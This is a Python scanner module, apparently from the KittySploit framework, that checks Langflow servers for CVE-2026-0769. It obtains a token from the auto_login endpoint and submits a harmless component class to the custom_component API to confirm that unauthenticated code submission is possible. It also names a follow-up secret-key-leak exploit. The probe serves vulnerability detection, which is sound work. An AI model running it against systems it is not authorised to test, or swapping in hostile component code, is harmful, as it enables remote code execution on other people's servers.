#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Langflow CVE-2026-0769 — auto_login + custom_component RCE surface."""

from __future__ import annotations

import json
import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_COMPONENT_CODE = (
    "from langflow.custom import Component\n"
    "from langflow.io import Output\n"
    "from langflow.schema import Data\n\n"
    "class KittyProbe(Component):\n"
    "    display_name = \"kitty_probe\"\n"
    "    description = \"kitty_probe\"\n"
    "    icon = \"bot\"\n"
    "    inputs = []\n"
    "    outputs = [Output(display_name=\"output\", name=\"output\", method=\"build_output\")]\n"
    "    def build_output(self) -> Data:\n"
    "        return Data(value=\"ok\")\n"
)


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Langflow CVE-2026-0769 custom_component detect",
        "description": (
            "Detects CVE-2026-0769: when AUTO_LOGIN is enabled, /api/v1/auto_login "
            "issues a JWT and /api/v1/custom_component accepts component code (RCE surface)."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-0769",
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-0769",
            "https://www.zerodayinitiative.com/advisories/ZDI-26-035/",
        ],
        "tags": ["web", "scanner", "langflow", "rce", "cve-2026-0769", "vkev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/langflow_detect",
                    "exploits/multi/http/langflow_cve_2026_33497_secret_key_leak",
                ],
            },
        },
    }

    def _extract_token(self, text: str) -> str:
        m = re.search(r'"access_token"\s*:\s*"([^"]+)"', text or "")
        return m.group(1) if m else ""

    def run(self):
        login = self.http_request("GET", "/api/v1/auto_login", allow_redirects=False)
        if not login or int(login.status_code or 0) != 200:
            return False
        token = self._extract_token(login.text or "")
        if not token:
            return False
        payload = json.dumps({"code": _COMPONENT_CODE, "frontend_node": {}})
        probe = self.http_request(
            "POST",
            "/api/v1/custom_component",
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {token}",
            },
            data=payload,
            allow_redirects=False,
        )
        if not probe:
            return False
        if int(probe.status_code or 0) not in (200, 201, 422):
            return False
        body = (probe.text or "").lower()
        if "unauthorized" in body or "invalid token" in body:
            return False
        self.set_info(
            severity="critical",
            cve="CVE-2026-0769",
            reason="Langflow auto_login JWT accepted by custom_component API",
            path="/api/v1/custom_component",
            confidence="high",
        )
        return True